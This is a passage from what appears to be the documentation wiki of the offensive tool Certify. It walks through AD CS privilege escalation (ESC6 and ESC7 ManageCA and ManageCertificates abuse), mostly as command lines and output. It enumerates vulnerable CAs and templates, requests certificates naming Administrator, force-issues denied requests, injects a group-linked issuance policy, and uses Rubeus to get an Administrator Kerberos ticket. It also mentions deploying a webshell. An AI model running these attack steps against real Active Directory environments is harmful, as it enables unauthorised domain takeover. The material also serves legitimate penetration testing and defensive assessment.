  - The `Certificate Templates` container
  - The `Certification Authorities` container
  - The `Enrollment Services` container
  - The `NTAuthCertificates` object

While Certify does not facilitate abuse-functions for most of these cases, we can search for misconfigured access controls in PKI-related objects using the `enum-pkiobjects` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-pkiobjects

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find PKI object controllers
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'

[*] PKI Object Controllers:

+   CORP\Domain Users (S-1-5-21-976219687-1556195986-4104514715-513)
+       GenericAll         LDAP://CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=corp,DC=local
        
Certify completed in 00:00:00.6567520
```

The above output shows that the `Domain Users` group has full control over all descendants of the `Certificate Templates` container.

# ESC6 - Request Attribute SAN (EDITF_ATTRIBUTESUBJECTALTNAME2)
ESC6 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from overly permissive certificate authority settings. Specifically, if the `EDITF_ATTRIBUTESUBJECTALTNAME2` setting has been enabled on a CA, any certificate request will allow the requester to submit an arbitrary Subject Alternative Name (SAN) request attribute. Essentially, this enables the `Enrollee Supplies Subject` setting from [ESC1](#esc1---misconfigured-client-authentication-templates) on every certificate template published by the CA.

However, with the introduction of *Strong Certificate Mapping*, ESC6 is no longer enough to perform privilege escalation in a patched environment. This is because the CA embeds a SID security extension matching the SID of the requesting user, and because the SAN specified with this vulnerability involves a special *request attribute* rather than allowing the requesting user to specify the subject details directly. Since the requesting user has no control over the rest of the subject details, it is unable to supply an arbitrary SID security extension.

Despite this, it is still possible to abuse ESC6 if the SID security extension is omitted due to [ESC9](#esc9---security-extension-disabled-on-certificate-template) or [ESC16](#esc16---security-extension-disabled-on-certificate-authority). This is because the Subject Alternative Name (SAN) extension supports a URL-based format (`tag:microsoft.com,2022-09-14:sid:<sid>`), which contains a SID of its own, and therefore allows strong certificate mapping in the abscence of a SID security extension.

We can search for certificate authorities with these vulnerabilities using the `enum-cas --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-cas --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate authorities
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Root CAs

    ...

[*] NTAuthCertificates - Certificates that enable authentication:

    ...

[*] Enterprise/enrollment certificate authorities:

    Enterprise CA Name            : CORP-CA01-CA
    DNS Hostname                  : ca01.corp.local
    FullName                      : ca01.corp.local\CORP-CA01-CA
    Flags                         : SUPPORTS_NT_AUTHENTICATION, CA_SERVERTYPE_ADVANCED
    Cert SubjectName              : CN=CORP-CA01-CA, DC=corp, DC=local
    Cert Thumbprint               : CFBDC6826AC074EF86BE7774F959A2FF5F322DDC
    Cert Serial                   : 12D3E574A63DE7854A9E5A1F4CD56490
    Cert Start Date               : 21/05/2025 12.13.47
    Cert End Date                 : 21/05/2030 12.23.46
    Cert Chain                    : CN=CORP-CA01-CA,DC=corp,DC=local
+   User Specifies SAN            : Enabled
    RPC Request Encryption        : Enabled
    RPC Admin Encryption          : Enabled
    Disabled Extensions           : <unknown> (1.3.6.1.4.1.311.25.2)
    Vulnerabilities
+     ESC6                        : The CA allows enrollees to specify SANs.
      ESC16                       : The CA has disabled the security extension.
    CA Permissions
      Owner: BUILTIN\Administrators             S-1-5-32-544

      Access Rights                                     Principal
      Allow  Enroll                                     NT AUTHORITY\Authenticated Users   S-1-5-11
    Enrollment Agent Restrictions : None

    Enabled Certificate Templates:
        ...

Certify completed in 00:00:00.4966358
```

If we can also identify a certificate template that is vulnerable to [ESC9](#esc9---security-extension-disabled-on-certificate-template) or identify [ESC16](#esc16---security-extension-disabled-on-certificate-authority) on the same certificate authority, we can request any certificate from the CA and include a Subject Alternative Name (SAN) for a target user that we want to impersonate (e.g. `Administrator`).

This can be done using the `request` command from Certify. The SAN can be in either of the formats `UserPrincipalName` (`--upn`), `DnsName` (`--dns`), or `Rfc822Name` (`--email`). The security identifier (SID) of the target user must also be supplied with the `--sid-url` parameter, which is automatically turned into a URL-based SAN string as previously described.

```
> Certify.exe request --ca ca01.corp.local\CORP-CA01-CA --template User --upn Administrator --sid-url S-1-5-21-976219687-1556195986-4104514715-500

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate

[*] Current user context    : CORP\lowpriv
[*] No subject name specified, using current context as subject.

[*] Template                : User
[*] Subject                 : CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local
[*] Subject Alt Name(s)     : Administrator, tag:microsoft.com,2022-09-14:sid:S-1-5-21-976219687-1556195986-4104514715-500
[*] Sid Extension           : S-1-5-21-976219687-1556195986-4104514715-500

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] CA Response             : The certificate has been issued.
[*] Request ID              : 1

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:03.7689651
```

When the certificate has been issued, it is printed to the console in a base64-encoded format. The format is supported by [Rubeus](https://github.com/GhostPack/Rubeus) and can be used to authenticate as the target user with the `asktgt` command by setting the `/certificate:` parameter to the output certificate.

```
> Rubeus.exe asktgt /user:Administrator /certificate:MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh... /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.0.2

[*] Action: Ask TGT

[*] Using PKINIT with etype rc4_hmac and subject: CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local
[*] Building AS-REQ (w/ PKINIT preauth) for: 'corp.local\Administrator'
[*] Using domain controller: 10.10.10.10:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIGcjCCBm6gAwIBBaEDAgEWooIFfzCCBXthggV3MIIFc6ADAgEFoQ8bDU1FR0FLRUsuTE9DQUyiIjAg
      ...
[+] Ticket successfully imported!

  ServiceName              :  krbtgt/corp.local
  ServiceRealm             :  CORP.LOCAL
  UserName                 :  Administrator
  UserRealm                :  CORP.LOCAL
  StartTime                :  02/07/2025 11.07.37
  EndTime                  :  02/07/2025 21.07.37
  RenewTill                :  09/07/2025 11.07.37
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  fsIjncNqfhwgn2G5ixAolw==
  ASREP (key)              :  67CA9CAE3051A4E05EB9CA2B9ED9309C
```

Since the `/ptt` parameter was supplied to [Rubeus](https://github.com/GhostPack/Rubeus) when requesting the TGT, the ticket has been injected into the Kerberos ticket list, and we should be able to authenticate as the target user and access systems that the target user has access to.

```pwsh
> Invoke-Command -ComputerName DC01 -ScriptBlock {whoami}
CORP\Administrator
```

# ESC7 - Vulnerable Certificate Authority Access Control
ESC7 is a misconfiguration in Active Directory Certificate Services (AD CS), which stems from overly permissive access controls on certificate authorities. Specifically, if a principal has privileged roles on a certificate authority, they can potentially elevate their privileges in the domain. The severity of this vulnerability depends largely on the delegated security role(s) and certificate authority configuration.

According to [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf), either of the following security roles comprise an ESC7 vulnerability:
- The `ManageCA` role (also called the `Administrator` role)
  - Allows the principal to manage configurations and settings on the CA.
- The `ManageCertificates` role (also called the `Officer` role)
  - Allows the principal to manage and issue certificates that are pending approval.

We can search for certificate authorities with excessive role delegations using the `enum-cas --filter-vulnerable` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-cas --filter-vulnerable --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate authorities
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Root CAs

    ...

[*] NTAuthCertificates - Certificates that enable authentication:

    ...

[*] Enterprise/enrollment certificate authorities:

    Enterprise CA Name            : CORP-CA01-CA
    DNS Hostname                  : ca01.corp.local
    FullName                      : ca01.corp.local\CORP-CA01-CA
    Flags                         : SUPPORTS_NT_AUTHENTICATION, CA_SERVERTYPE_ADVANCED
    Cert SubjectName              : CN=CORP-CA01-CA, DC=corp, DC=local
    Cert Thumbprint               : CFBDC6826AC074EF86BE7774F959A2FF5F322DDC
    Cert Serial                   : 12D3E574A63DE7854A9E5A1F4CD56490
    Cert Start Date               : 21/05/2025 12.13.47
    Cert End Date                 : 21/05/2030 12.23.46
    Cert Chain                    : CN=CORP-CA01-CA,DC=corp,DC=local
    User Specifies SAN            : Disabled
    RPC Request Encryption        : Enabled
    RPC Admin Encryption          : Enabled
    Vulnerabilities
+     ESC7                        : The CA has insecure delegated security roles or permissions.
    CA Permissions
      Owner: BUILTIN\Administrators             S-1-5-32-544

      Access Rights                                     Principal
      Allow  Enroll                                     NT AUTHORITY\Authenticated Users   S-1-5-11
+     Allow  ManageCA, ManageCertificates               CORP\Domain Users                  S-1-5-21-976219687-1556195986-4104514715-513
    Enrollment Agent Restrictions : None

    Enabled Certificate Templates:
        ...

Certify completed in 00:00:00.6622110
```

As seen in the `CA Permissions` section, arbitrary principals can have delegated security roles on certificate authorities. The abuse scenario for this vulnerability can vary depending on the delegated security role, but we have detailed some attack scenarios for each role in the following sections.

## ManageCA
The [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf) white-paper describes enabling [ESC6](#esc6---request-attribute-san-editf_attributesubjectaltname2) as one of the possible `ManageCA` attack vectors, but there are many other ways to abuse the security role.
- Enable [ESC6](#esc6---request-attribute-san-editf_attributesubjectaltname2) and perform the relevant attack.
  - This can be toggled on/off with: `Certify.exe manage-ca --ca <ca> --esc6`
- Enable [ESC11](#esc11---ntlm-relay-to-ad-cs-rpc-interfaces) and carry out the relevant attack.
  - This can be toggled on/off with: `Certify.exe manage-ca --ca <ca> --esc11-req` (for the `ICertRequest` interface)
  - This can be toggled on/off with: `Certify.exe manage-ca --ca <ca> --esc11-adm` (for the `ICertAdmin` interface)
- Enable [ESC16](#esc16---security-extension-disabled-on-certificate-authority) and carry out the relevant attack.
  - This can be toggled on/off with: `Certify.exe manage-ca --ca <ca> --esc16`
- Enable a disabled certificate template that is vulnerable to another escalation technique.
  - These can be enabled/disabled with: `Certify.exe manage-ca --ca <ca> --template <template>`
- Issue a certificate request that has failed due to access violation.
  - These can be issued with: `Certify.exe manage-ca --ca <ca> --issue-id <request id>`
  - This attack requires the `ManageCertificates` security role.
- Coerce the CA server to authenticate over NTLM (and relay) via CRL Distribution Points (CDPs).
  - For more information, please refer to [this blogpost](https://www.tarlogic.com/blog/ad-cs-manageca-rce/).
- Obtain RCE on the CA server by deploying a webshell via CRL Distribution Points (CDPs).
  - For more information, please refer to [this blogpost](https://www.tarlogic.com/blog/ad-cs-manageca-rce/).

Enabling [ESC6](#esc6---request-attribute-san-editf_attributesubjectaltname2), [ESC11](#esc11---ntlm-relay-to-ad-cs-rpc-interfaces) or [ESC16](#esc16---security-extension-disabled-on-certificate-authority) may require a restart, so the easiest way to abuse the `ManageCA` role is definitely to issue a failed certificate request. To do this, we need to identify a certificate template for which we do not have enrollment privileges but that has all the attributes required to be vulnerable to another escalation technique. 

We can search for certificate templates that have all the attributes required for the [ESC1](#esc1---misconfigured-client-authentication-templates) abuse scenario (save for enrollment rights) using the `enum-templates --filter-client-auth --filter-supply-subject` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates --filter-client-auth --filter-supply-subject --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Certificate templates found using the current filter parameters:

    Template Name                         : CustomUser
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
+   Certificate Name Flag                 : ENROLLEE_SUPPLIES_SUBJECT
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS
+   Manager Approval Required             : False
+   Authorized Signatures Required        : 0
+   Extended Key Usage                    : Client Authentication, Encrypting File System, Secure Email
    Certificate Application Policies      : Client Authentication, Encrypting File System, Secure Email
    Permissions
      Enrollment Permissions
      Object Control Permissions
        
Certify completed in 00:00:01.0499119
```

If we can only identify certificate templates that are disabled (i.e. not published by any certificate authorities), we can simply enable them on an arbitrary certificate authority using the following command:
- `Certify.exe manage-ca --ca <ca> --template <template>`

Once we have identified a desirable certificate template, we can request a certificate based on the template from any user, and include a Subject Alternative Name (SAN) for a target user that we want to impersonate (e.g. `Administrator`). 

This can be done using the `request` command from Certify. The SAN can be in either of the formats `UserPrincipalName` (`--upn`), `DnsName` (`--dns`), or `Rfc822Name` (`--email`). For environments where *Strong Certificate Mapping* is enabled, the security identifier (SID) of the target user must also be supplied with the `--sid` parameter.

```
> Certify.exe request --ca ca01.corp.local\CORP-CA01-CA --template CustomUser --upn Administrator --sid S-1-5-21-976219687-1556195986-4104514715-500

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate

[*] Current user context    : CORP\lowpriv
[*] No subject name specified, using current context as subject.

[*] Template                : CustomUser
[*] Subject                 : CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local
[*] Subject Alt Name(s)     : Administrator
[*] Sid Extension           : S-1-5-21-976219687-1556195986-4104514715-500

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[!] CA Response             : The submission failed: Denied by Policy Module
[!] Last status             : 0x80094012
[*] Request ID              : 1337

[X] Error requesting the certificate: certificate has not yet been issued! (disposition: 2)

[*] Private Key (PEM)       :

LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQ0KT...

Certify completed in 00:00:03.6075110
```

Once the certificate request has failed, the private key used for the certificate request is printed, and we must save this for later.

We need the `ManageCertificates` role for the next step. If we do not have the role, we can grant it with the following command:
- `Certify.exe manage-ca --ca <ca> --officer <sid>`

With both the `ManageCA` and the `ManageCertificates` roles, we can force-issue the certificate request.

```
> Certify.exe manage-ca --ca ca01.corp.local\CORP-CA01-CA --issue-id 1337

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Manage a certificate authority

[*] Attempting to issue certificate request with ID = '1337'.
[+] The certificate request with ID = '1337' was issued.

Certify completed in 00:00:00.1490875
```

Now that the certificate request has been issued, we can go ahead and download the certificate from the CA. This can be done using the `request-download` command from Certify. We can include the private key from our certificate request to form a fully authenticatable PKCS12 (PFX) certificate.

```
Certify.exe request-download --ca ca01.corp.local\CORP-CA01-CA --id 1337 --private-key LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQ0KT...

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Download a certificate

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] Request ID              : 1337

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:00.2616489
```

Once we have obtained the certificate, we can authenticate as the target principal by presenting the issued certificate. This can be done using [Rubeus](https://github.com/GhostPack/Rubeus) with the `asktgt` command.

```
> Rubeus.exe asktgt /user:Administrator /certificate:MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh... /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.0.2

[*] Action: Ask TGT

[*] Using PKINIT with etype rc4_hmac and subject: CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local
[*] Building AS-REQ (w/ PKINIT preauth) for: 'corp.local\Administrator'
[*] Using domain controller: 10.10.10.10:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIGcjCCBm6gAwIBBaEDAgEWooIFfzCCBXthggV3MIIFc6ADAgEFoQ8bDU1FR0FLRUsuTE9DQUyiIjAg
      ...
[+] Ticket successfully imported!

  ServiceName              :  krbtgt/corp.local
  ServiceRealm             :  CORP.LOCAL
  UserName                 :  Administrator
  UserRealm                :  CORP.LOCAL
  StartTime                :  30/06/2025 18.13.10
  EndTime                  :  01/07/2025 04.13.10
  RenewTill                :  07/07/2025 18.13.10
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  wAFNZlLQrfb4N92MQjR1fw==
  ASREP (key)              :  16C90B51B01389B03C92F422EFBFF805
```

Since the `/ptt` parameter was supplied to [Rubeus](https://github.com/GhostPack/Rubeus) when requesting the TGT, the ticket has been injected into the Kerberos ticket list, and we should be able to authenticate as the target user and access systems that the target user has access to.

```pwsh
> Invoke-Command -ComputerName DC01 -ScriptBlock {whoami}
CORP\Administrator
```

## ManageCertificates
The [Certified Pre-Owned](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf) white-paper describes approving pending certificates as a possible `ManageCertificates` attack vector, and as such require a certificate template with the following criteria:
- The enterprise CA grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request any certificates from the CA.
- The certificate template grants enrollment rights to the attacker-controlled user.
  - Otherwise, the user would be unable to request certificates based on the specific template.
- The "manager approval" feature is **enabled** for the certificate template.
  - Otherwise, the `ManageCertificates` role would not be able to manage and issue the certificate request.
- The "authorized signature" feature is disabled for the certificate template.
  - Otherwise, an enrollment agent would need to sign the certificate request on behalf of the requester.

Additionally, in order to perform privilege escalation, the certificate template must match the criteria of another vulnerability 
- The certificate template defines a client authentication EKU and allows the requester to specify subject details ([ESC1](#esc1---misconfigured-client-authentication-templates)).
  - `Client Authentication` (`1.3.6.1.5.5.7.3.2`)
  - `PKINIT Client Authentication` (`1.3.6.1.5.2.3.4`)
  - `Smart Card Logon` (`1.3.6.1.4.1.311.20.2.2`)
  - `Any Purpose` (`2.5.29.37.0`)
  - `Subordinate CA` (No EKUs)
- The certificate template defines the `Any Purpose` (`2.5.29.37.0`) EKU or `Subordinate CA` (No EKUs) ([ESC2](#esc2---misconfigured-any-purpose-templates)).
- The certificate template defines the `Certificate Request Agent` (`1.3.6.1.4.1.311.20.2.1`) EKU ([ESC3](#esc3---misconfigured-certificate-request-agent-templates)).

We can search for certificate templates that require manager approval using the `enum-templates --filter-manager-approval` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```diff
> Certify.exe enum-templates enum-templates --filter-enabled --filter-client-auth --filter-manager-approval --hide-admins

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find certificate templates
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'
[*] Classifying vulnerabilities in the context of built-in low-privileged domain groups.

[*] Listing info about the enterprise certificate authority 'CORP-CA01-CA'

    ...

[*] Certificate templates found using the current filter parameters:

    Template Name                         : CustomUser_ManualAuth
    Enabled                               : True
    Publishing CAs                        : ca01.corp.local\CORP-CA01-CA
    Schema Version                        : 2
    Validity Period                       : 1 year
    Renewal Period                        : 6 weeks
    Certificate Name Flag                 : SUBJECT_ALT_REQUIRE_UPN
    Enrollment Flag                       : INCLUDE_SYMMETRIC_ALGORITHMS, PUBLISH_TO_DS
+   Manager Approval Required             : True
+   Authorized Signatures Required        : 0
+   Extended Key Usage                    : Client Authentication, Encrypting File System, Secure Email
    Certificate Application Policies      : Client Authentication, Encrypting File System, Secure Email
    Permissions
      Enrollment Permissions
+       Enrollment Rights           : CORP\Domain Users               S-1-5-21-976219687-1556195986-4104514715-513
      Object Control Permissions
        
Certify completed in 00:00:01.0499119
```

If the above certificate had the `ENROLLEE_SUPPLIES_SUBJECT` flag in the `Certificate Name Flag` attribute, it would be possible to perform an [ESC1](#esc1---misconfigured-client-authentication-templates) attack, but with the slight variation of requiring manual manager approval using the `ManageCertificates` role. This would allow us to bypass the "manager approval has to be disabled" constraint for the [ESC1](#esc1---misconfigured-client-authentication-templates) vulnerability.

However, since this is not the case, another solution must be found. [Valdemar Carøe](https://www.linkedin.com/in/valdemar-car%C3%B8e/) and [Jonas Bülow Knudsen](https://medium.com/@jonasblowknudsen) have recently discovered a new technique inspired by the [ESC13](#esc13---authentication-mechanism-assurance-ama) misconfiguration, which requires the existence of a group-linked enterprise OID (issuance policy). The issuance policy does not have to be applied to any certificate template, it just has to exist.

We can search for group-linked enterprise OIDs using the `enum-pkiobjects --show-linked-oids` command from Certify. For more information about the command and its parameters, please refer to the [Command Overview](1-‐-Command-Overview) page.

```
> Certify.exe enum-pkiobjects --show-linked-oids

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Find PKI object controllers
[*] Using the search base 'CN=Configuration,DC=corp,DC=local'

[*] PKI Object Controllers:

    ...

[*] Group-linked Enterprise OIDs:

Oid          :  1.3.6.1.4.1.311.21.8.5416619.5330661.8209312.10827481.9506053.121.1087175.7443011
Display Name :  Temporary Admin Issuance
Linked Group :  CN=TemporaryAdmins,OU=Groups,OU=Corp,DC=corp,DC=local

Certify completed in 00:00:00.7806492
```

Once we have identified a group-linked enterprise OID, we can evaluate if the group is worth compromising. This includes checking what the group is a member of, and what access control permissions the group has across the environment.

```pwsh
PS > Get-ADGroup TemporaryAdmins -Properties MemberOf,Members

DistinguishedName : CN=TemporaryAdmins,OU=Groups,OU=Corp,DC=corp,DC=local
GroupCategory     : Security
GroupScope        : Universal
MemberOf          : {CN=Enterprise Admins,CN=Users,DC=corp,DC=local}
Members           : {}
Name              : TemporaryAdmins
ObjectClass       : group
ObjectGUID        : 96a21f6c-8b35-4654-bc7d-4b9b7a40fbdd
SamAccountName    : TemporaryAdmins
SID               : S-1-5-21-976219687-1556195986-4104514715-1102
```

Since the `TemporaryAdmins` group is a member of the `Enterprise Admins` group, we deem that it is worth compromising, so we request a certificate from the manager approval template using the `request` command from Certify.

```
> Certify.exe request --ca ca01.corp.local\CORP-CA01-CA --template CustomUser_ManualAuth

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Request a certificate

[*] Current user context    : CORP\lowpriv
[*] No subject name specified, using current context as subject.

[*] Template                : CustomUser_ManualAuth
[*] Subject                 : CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] CA Response             : The certificate is still pending.
[*] Request ID              : 1337

[X] Error requesting the certificate: certificate has not yet been issued! (disposition: 5)

[*] Private Key (PEM)       :

LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQ0KT...

Certify completed in 00:00:03.5423104
```

Once the certificate request has failed, the private key used for the certificate request is printed, and we must save this for later.

Using the `ManageCertificates` role, we can now inject the group-linked issuance policy into the pending certificate request using the `manage-ca --ca <ca> --issuance-policy <request id>:<policy oid>` command from Certify.

```
> Certify.exe manage-ca --ca ca01.corp.local\CORP-CA01-CA --issuance-policy 1337:1.3.6.1.4.1.311.21.8.5416619.5330661.8209312.10827481.9506053.121.1087175.7443011

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Manage a certificate authority

[*] Attempting to set issuance policies for targeted certificate requests.
[+] Successfully set issuance policies for certificate request with ID = '1337'.

Certify completed in 00:00:00.1322311
```

Once the issuance policy is injected, we can issue (manager-approve) the certificate request.

```
> Certify.exe manage-ca --ca ca01.corp.local\CORP-CA01-CA --issue-id 1337

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Manage a certificate authority

[*] Attempting to issue certificate request with ID = '1337'.
[+] The certificate request with ID = '1337' was issued.

Certify completed in 00:00:00.1393129
```

Now that the certificate request has been issued, we can go ahead and download the certificate from the CA. This can be done using the `request-download` command from Certify. We can include the private key from our certificate request to form a fully authenticatable PKCS12 (PFX) certificate.

```
Certify.exe request-download --ca ca01.corp.local\CORP-CA01-CA --id 1337 --private-key LS0tLS1CRUdJTiBSU0EgUFJJVkFURSBLRVktLS0tLQ0KT...

   _____          _   _  __
  / ____|        | | (_)/ _|
 | |     ___ _ __| |_ _| |_ _   _
 | |    / _ \ '__| __| |  _| | | |
 | |___|  __/ |  | |_| | | | |_| |
  \_____\___|_|   \__|_|_|  \__, |
                             __/ |
                            |___./
  v2.0.0

[*] Action: Download a certificate

[*] Certificate Authority   : ca01.corp.local\CORP-CA01-CA
[*] Request ID              : 1337

[*] Certificate (PFX)       :

MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh...

Certify completed in 00:00:00.2616489
```

Once we have obtained the certificate, we can pass it to [Rubeus](https://github.com/GhostPack/Rubeus) with the `asktgt` command using our low-privileged user.

```
> Rubeus.exe asktgt /user:Administrator /certificate:MIACAQMwgAYJKoZIhvcNAQcBoIAkgASCA+gwgDCABgkqh... /ptt

   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.0.2

[*] Action: Ask TGT

[*] Using PKINIT with etype rc4_hmac and subject: CN=lowpriv, OU=Users, OU=Corp, DC=corp, DC=local
[*] Building AS-REQ (w/ PKINIT preauth) for: 'corp.local\Administrator'
[*] Using domain controller: 10.10.10.10:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIGcjCCBm6gAwIBBaEDAgEWooIFfzCCBXthggV3MIIFc6ADAgEFoQ8bDU1FR0FLRUsuTE9DQUyiIjAg
      ...
[+] Ticket successfully imported!

  ServiceName              :  krbtgt/corp.local
  ServiceRealm             :  CORP.LOCAL
  UserName                 :  Administrator
  UserRealm                :  CORP.LOCAL
  StartTime                :  30/06/2025 18.13.10
  EndTime                  :  01/07/2025 04.13.10
  RenewTill                :  07/07/2025 18.13.10
  Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
  KeyType                  :  rc4_hmac
  Base64(key)              :  wAFNZlLQrfb4N92MQjR1fw==
  ASREP (key)              :  16C90B51B01389B03C92F422EFBFF805
```

Since the `/ptt` parameter was supplied to [Rubeus](https://github.com/GhostPack/Rubeus) when requesting the TGT, we should now have a ticket in our Kerberos ticket list that contains `Enterprise Admins` membership. We can verify this by attempting to execute `whoami /all` on a domain controller.

```pwsh
